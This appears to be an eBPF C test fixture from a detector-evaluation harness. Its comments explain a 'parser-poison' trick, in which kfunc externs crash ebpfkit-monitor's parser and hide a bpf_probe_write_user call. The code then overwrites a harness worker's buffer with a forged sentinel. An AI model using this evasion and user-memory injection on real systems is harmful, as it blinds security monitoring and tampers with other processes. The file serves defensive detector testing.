// combo.bpf.c — evade the helper-based detector WITHOUT dropping the flagged
// write, loadable-corpus rewrite (Task 7, docs/superpowers/specs/2026-11-28-loadable-corpus-design.md).
//
// Idea B (parser-poison, technique unchanged): the attack still uses
// bpf_probe_write_user (helper #36) to do the real work — we do NOT try to
// replace it (no kfunc provides an arbitrary user-memory write; Idea A fails
// the same wall as everything else). Instead the throwaway kfunc pair
// bpf_rcu_read_lock / bpf_rcu_read_unlock introduces a .ksyms section the
// detector's 2021-era ebpf-go parser cannot handle, so ebpfkit-monitor aborts
// on parse and never reports the #36 sitting right next to it.
//
// Helper-id map (preserved EXACTLY): #36 bpf_probe_write_user (WATCHED — this
// object is CAUGHT at D2 and D3; that is the fixture's point).
// kfuncs (names preserved EXACTLY): bpf_rcu_read_lock, bpf_rcu_read_unlock.
// Section preserved EXACTLY: kprobe/do_nanosleep.
//
// CO-RE rewrite changes: includes "vmlinux-local.h", the kfuncs become real
// __ksym externs (same .ksyms symbols the parser chokes on), and the write
// lands on a harness target — the original wrote a scratch global (a kernel
// address bpf_probe_write_user always fails access_ok on); the rewrite writes
// the harness worker's fixed mmap() buffer instead.
//
// Deed (manifest isolated-vm/deed/manifests/falsify/combo.manifest.json):
// `falsify.sh worker-fixed --sleep` mmaps a page at the fixed harness address
// (FIXED_BUF 0x300000000000 — manifest env FIXED_BUF_ADDR, baked into this
// object's .rodata), raw read(2)s the plant canary into it, then nanosleep()s;
// the nanosleep fires this kprobe IN THE WORKER'S CONTEXT and #36 overwrites
// the worker's buffer with the forged sentinel FAKE-INJECTED-BY-EBPF.
// Unmapped in every other address space: any other sleeper's copy of this
// program fails access_ok on the fixed address and is a harmless no-op — the
// write only ever lands on the harness worker's own buffer.
//
// Attach: kprobe do_nanosleep (kernel/time/hrtimer.c, reached from every
// nanosleep(2)/clock_nanosleep(2) — no substitute needed on 6.8.0-147-generic
// if kallsyms resolves it; the deed boot records the resolution).
//
// Verified (manifest verify): the worker's received bytes (falsify.sh
// verify-fake) contain the sentinel and NOT the canary.

#include "vmlinux-local.h"
#include <bpf/bpf_helpers.h>

char LICENSE[] SEC("license") = "GPL";

extern void bpf_rcu_read_lock(void) __ksym;      /* parser-poison kfunc */
extern void bpf_rcu_read_unlock(void) __ksym;

/* The harness worker's fixed mmap() address (falsify.sh worker-fixed; must
 * match the manifest env FIXED_BUF_ADDR). */
static const volatile __u64 fixed_buf = 0x300000000000ULL;

static const char FAKE[] = "FAKE-INJECTED-BY-EBPF";

SEC("kprobe/do_nanosleep")
int probe(void *ctx)
{
    bpf_rcu_read_lock();
    /* 36 — THE flagged write: overwrite the harness worker's fixed read buffer */
    bpf_probe_write_user((void *)(unsigned long)fixed_buf, FAKE, sizeof(FAKE));
    bpf_rcu_read_unlock();
    return 0;
}